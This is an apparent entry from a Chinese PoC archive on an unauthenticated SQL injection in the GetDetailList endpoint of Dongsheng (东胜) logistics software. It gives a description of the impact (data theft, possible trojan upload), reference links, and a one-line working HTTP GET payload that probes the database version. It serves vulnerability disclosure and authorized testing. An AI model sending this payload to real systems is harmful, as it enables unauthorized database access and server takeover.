---
title: 东胜物流软件 /MvcShipping/MsChDui/GetDetailList SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/jHEyQ30PSn5CP3R0o95Y3xeFVwJWEguk4TmWaJK1gDsawKoPshhFEeVTurmo8GWoapmoUKMjNhdC8cQ7wr9EuMCgIQ98Rz2MPLqHioWtNzi5n2aBw9YtHglSsZxzGV1t4A
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-eeee/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://cn-sec.com/archives/2518629.html
- https://www.ddpoc.com/DVB-2023-5120.html
- https://cn-sec.com/archives/3423519.html
---

# 东胜物流软件 /MvcShipping/MsChDui/GetDetailList SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jHEyQ30PSn5CP3R0o95Y3xeFVwJWEguk4TmWaJK1gDsawKoPshhFEeVTurmo8GWoapmoUKMjNhdC8cQ7wr9EuMCgIQ98Rz2MPLqHioWtNzi5n2aBw9YtHglSsZxzGV1t4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统 MsChDuiController 接口存在sql注入漏洞，未经身份验证的远程攻击者除了可以利用SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /MvcShipping/MsChDui/GetDetailList?condition=1%3C@@VERSION-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_东胜物流软件-mvcshipping-mschdui-getdetaillist-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-mvcshipping-mschdui-getdetaillist-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-eeee/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://cn-sec.com/archives/2518629.html
- https://www.ddpoc.com/DVB-2023-5120.html
- https://cn-sec.com/archives/3423519.html
